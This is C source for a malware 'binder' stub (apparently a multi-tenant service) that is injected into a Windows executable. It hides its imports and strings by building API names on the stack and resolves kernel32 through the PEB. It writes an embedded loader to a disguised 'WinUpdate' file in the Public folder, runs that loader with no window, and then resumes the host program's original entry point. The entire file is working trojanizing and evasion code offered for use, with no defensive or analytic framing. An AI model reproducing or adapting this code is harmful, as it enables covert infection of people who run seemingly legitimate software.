// 2PLAYERS Binder v2 stub x86 (PE32), position-independent.
// Sem imports e sem strings literais: nomes de API e caminho sao montados no
// stack, entao o linker nao cria .rdata/.reloc. O stub acha sua secao .2p pelo
// PEB, grava o loader x64 do tenant em Public, inicia o x64 e salta para o
// entrypoint original x86.
#include <stddef.h>
#include <stdint.h>

typedef void* HANDLE;
typedef uint32_t DWORD;
typedef int BOOL;

typedef struct {
    uint16_t Length;
    uint16_t MaximumLength;
    wchar_t* Buffer;
} MyUString;

typedef struct {
    void* Flink;
    void* Blink;
} MyListEntry;

typedef struct {
    MyListEntry InLoadOrderLinks;
    MyListEntry InMemoryOrderLinks;
    MyListEntry InInitializationOrderLinks;
    void* DllBase;
    void* EntryPoint;
    uint32_t SizeOfImage;
    MyUString FullDllName;
    MyUString BaseDllName;
} MyLdrEntry;

typedef struct {
    uint32_t cb;
    wchar_t* lpReserved;
    wchar_t* lpDesktop;
    wchar_t* lpTitle;
    uint32_t dwX;
    uint32_t dwY;
    uint32_t dwXSize;
    uint32_t dwYSize;
    uint32_t dwXCountChars;
    uint32_t dwYCountChars;
    uint32_t dwFillAttribute;
    uint32_t dwFlags;
    uint16_t wShowWindow;
    uint16_t cbReserved2;
    uint8_t* lpReserved2;
    HANDLE hStdInput;
    HANDLE hStdOutput;
    HANDLE hStdError;
} MyStartupInfo;

typedef struct {
    HANDLE hProcess;
    HANDLE hThread;
    uint32_t dwProcessId;
    uint32_t dwThreadId;
} MyProcessInfo;

typedef struct {
    char magic[8];
    uint32_t original_entry_rva;
    uint32_t loader_offset;
    uint32_t loader_size;
    uint32_t reserved;
} StubHeader;

typedef HANDLE (__attribute__((stdcall)) *CreateFileW_t)(
    const wchar_t*, uint32_t, uint32_t, void*, uint32_t, uint32_t, HANDLE);
typedef BOOL (__attribute__((stdcall)) *WriteFile_t)(
    HANDLE, const void*, uint32_t, uint32_t*, void*);
typedef BOOL (__attribute__((stdcall)) *CloseHandle_t)(HANDLE);
typedef BOOL (__attribute__((stdcall)) *CreateProcessW_t)(
    const wchar_t*, wchar_t*, void*, void*, BOOL, uint32_t, void*,
    const wchar_t*, MyStartupInfo*, MyProcessInfo*);
typedef uint32_t (__attribute__((stdcall)) *GetCurrentProcessId_t)(void);

static void put4(char* p, char a, char b, char c, char d) {
    p[0] = a; p[1] = b; p[2] = c; p[3] = d;
}

static void putw(wchar_t* p, int index, wchar_t value) {
    p[index] = value;
}

static void zero_memory(void* data, uint32_t size) {
    unsigned char* bytes = (unsigned char*)data;
    for (uint32_t i = 0; i < size; ++i) bytes[i] = 0;
}

static uint32_t read_peb(void) {
    uint32_t value = 0;
    __asm__ volatile("movl %%fs:0x30, %0" : "=r"(value));
    return value;
}

static int ascii_equal_ci(const char* a, const char* b) {
    while (*a && *b) {
        char ca = *a;
        char cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca = (char)(ca + 32);
        if (cb >= 'A' && cb <= 'Z') cb = (char)(cb + 32);
        if (ca != cb) return 0;
        ++a;
        ++b;
    }
    return *a == 0 && *b == 0;
}

static void make_kernel32_name(char* name) {
    zero_memory(name, 16);
    put4(name, 'k', 'e', 'r', 'n');
    put4(name + 4, 'e', 'l', '3', '2');
    put4(name + 8, '.', 'd', 'l', 'l');
}

static void make_api_name(char* name, int which) {
    zero_memory(name, 24);
    if (which == 0) {       // CreateFileW
        put4(name, 'C', 'r', 'e', 'a');
        put4(name + 4, 't', 'e', 'F', 'i');
        put4(name + 8, 'l', 'e', 'W', '\0');
    } else if (which == 1) { // WriteFile
        put4(name, 'W', 'r', 'i', 't');
        put4(name + 4, 'e', 'F', 'i', 'l');
        put4(name + 8, 'e', '\0', '\0', '\0');
    } else if (which == 2) { // CloseHandle
        put4(name, 'C', 'l', 'o', 's');
        put4(name + 4, 'e', 'H', 'a', 'n');
        put4(name + 8, 'd', 'l', 'e', '\0');
    } else if (which == 3) { // CreateProcessW
        put4(name, 'C', 'r', 'e', 'a');
        put4(name + 4, 't', 'e', 'P', 'r');
        put4(name + 8, 'o', 'c', 'e', 's');
        put4(name + 12, 's', 'W', '\0', '\0');
    } else if (which == 4) { // GetCurrentProcessId
        put4(name, 'G', 'e', 't', 'C');
        put4(name + 4, 'u', 'r', 'r', 'e');
        put4(name + 8, 'n', 't', 'P', 'r');
        put4(name + 12, 'o', 'c', 'e', 's');
        put4(name + 16, 's', 'I', 'd', '\0');
    } else {
        put4(name, 's', 't', 'u', 'b');
        put4(name + 4, 'x', '\0', '\0', '\0');
    }
}

static void* find_kernel32(void) {
    uint32_t peb = read_peb();
    uint32_t ldr = *(uint32_t*)(peb + 0x0c);
    uint32_t head = ldr + 0x14;
    uint32_t current = *(uint32_t*)head;
    char expected[16];
    make_kernel32_name(expected);
    while (current != head) {
        MyLdrEntry* entry =
            (MyLdrEntry*)(current - offsetof(MyLdrEntry, InMemoryOrderLinks));
        if (entry->BaseDllName.Buffer && entry->BaseDllName.Length == 24) {
            char name[16];
            zero_memory(name, sizeof(name));
            for (int i = 0; i < 12; ++i) {
                name[i] = (char)entry->BaseDllName.Buffer[i];
            }
            if (ascii_equal_ci(name, expected)) return entry->DllBase;
        }
        current = *(uint32_t*)current;
    }
    return 0;
}

static void* find_export(void* module, const char* name) {
    if (!module) return 0;
    unsigned char* base = (unsigned char*)module;
    uint32_t pe_offset = *(uint32_t*)(base + 0x3c);
    if (!pe_offset) return 0;
    uint32_t export_rva = *(uint32_t*)(base + pe_offset + 24 + 0x60);
    if (!export_rva) return 0;
    unsigned char* exp = base + export_rva;
    uint32_t name_count = *(uint32_t*)(exp + 0x18);
    uint32_t names_rva = *(uint32_t*)(exp + 0x20);
    uint32_t ordinals_rva = *(uint32_t*)(exp + 0x24);
    uint32_t functions_rva = *(uint32_t*)(exp + 0x1c);
    uint32_t* names = (uint32_t*)(base + names_rva);
    uint16_t* ordinals = (uint16_t*)(base + ordinals_rva);
    uint32_t* functions = (uint32_t*)(base + functions_rva);
    for (uint32_t i = 0; i < name_count; ++i) {
        const char* exported = (const char*)(base + names[i]);
        if (ascii_equal_ci(exported, name)) {
            return base + functions[ordinals[i]];
        }
    }
    return 0;
}

static uint8_t* find_own_section(void) {
    uint32_t peb = read_peb();
    uint32_t image = *(uint32_t*)(peb + 0x08);
    if (!image) return 0;
    unsigned char* base = (unsigned char*)image;
    uint32_t pe = *(uint32_t*)(base + 0x3c);
    if (!pe) return 0;
    uint16_t sections = *(uint16_t*)(base + pe + 6);
    uint16_t optional_size = *(uint16_t*)(base + pe + 20);
    unsigned char* section = base + pe + 24 + optional_size;
    for (uint16_t i = 0; i < sections; ++i, section += 40) {
        if (section[0] == '.' && section[1] == '2' && section[2] == 'p') {
            uint32_t rva = *(uint32_t*)(section + 12);
            return base + rva;
        }
    }
    return 0;
}

static wchar_t* append_uint(wchar_t* out, uint32_t value) {
    wchar_t digits[16];
    int count = 0;
    do {
        digits[count++] = (wchar_t)(L'0' + (value % 10));
        value /= 10;
    } while (value != 0);
    while (count > 0) *out++ = digits[--count];
    return out;
}

static void build_path(wchar_t* out) {
    // C:\Users\Public\WinUpdate_
    putw(out, 0, 'C'); putw(out, 1, ':'); putw(out, 2, '\\'); putw(out, 3, 'U');
    putw(out, 4, 's'); putw(out, 5, 'e'); putw(out, 6, 'r'); putw(out, 7, 's');
    putw(out, 8, '\\'); putw(out, 9, 'P'); putw(out, 10, 'u'); putw(out, 11, 'b');
    putw(out, 12, 'l'); putw(out, 13, 'i'); putw(out, 14, 'c'); putw(out, 15, '\\');
    putw(out, 16, 'W'); putw(out, 17, 'i'); putw(out, 18, 'n'); putw(out, 19, 'U');
    putw(out, 20, 'p'); putw(out, 21, 'd'); putw(out, 22, 'a'); putw(out, 23, 't');
    putw(out, 24, 'e'); putw(out, 25, '_');
}

__attribute__((noreturn)) void stub_entry(void) {
    uint32_t peb = read_peb();
    uint32_t image_base = *(uint32_t*)(peb + 0x08);
    StubHeader* header = (StubHeader*)find_own_section();
    if (!header) {
        for (;;) { }
    }
    uint32_t original_entry = header->original_entry_rva;
    uint32_t loader_offset = header->loader_offset;
    uint32_t loader_size = header->loader_size;
    const unsigned char* loader =
        (const unsigned char*)header + loader_offset;

    void* kernel32 = find_kernel32();
    char api[24];
    make_api_name(api, 0);
    CreateFileW_t create_file = (CreateFileW_t)find_export(kernel32, api);
    make_api_name(api, 1);
    WriteFile_t write_file = (WriteFile_t)find_export(kernel32, api);
    make_api_name(api, 2);
    CloseHandle_t close_handle = (CloseHandle_t)find_export(kernel32, api);
    make_api_name(api, 3);
    CreateProcessW_t create_process = (CreateProcessW_t)find_export(kernel32, api);
    make_api_name(api, 4);
    GetCurrentProcessId_t get_pid = (GetCurrentProcessId_t)find_export(kernel32, api);

    if (create_file && write_file && close_handle && create_process && get_pid &&
        loader_size > 0) {
        wchar_t path[128];
        zero_memory(path, sizeof(path));
        build_path(path);
        wchar_t* cursor = append_uint(path + 26, get_pid());
        putw(cursor, 0, '.'); putw(cursor, 1, 'e'); putw(cursor, 2, 'x'); putw(cursor, 3, 'e');
        putw(cursor, 4, '\0');
        HANDLE file = create_file(path, 0x40000000u, 0, 0, 2, 2, 0);
        if (file != (HANDLE)(intptr_t)-1) {
            DWORD written = 0;
            DWORD total = loader_size;
            BOOL ok = write_file(file, loader, total, &written, 0);
            close_handle(file);
            if (ok && written == total) {
                wchar_t command[160];
                zero_memory(command, sizeof(command));
                wchar_t* cmd = command;
                *cmd++ = L'"';
                for (uint32_t i = 0; path[i] && i < 120; ++i) *cmd++ = path[i];
                *cmd++ = L'"';
                MyStartupInfo startup;
                MyProcessInfo process;
                zero_memory(&startup, sizeof(startup));
                zero_memory(&process, sizeof(process));
                startup.cb = (uint32_t)sizeof(startup);
                startup.dwFlags = 1;
                startup.wShowWindow = 0;
                if (create_process(path, command, 0, 0, 0, 0x08000000u, 0, 0,
                                   &startup, &process)) {
                    close_handle(process.hThread);
                    close_handle(process.hProcess);
                }
            }
        }
    }

    void* target = (void*)(image_base + original_entry);
    __asm__ volatile("jmp *%0" : : "r"(target));
    __builtin_unreachable();
}
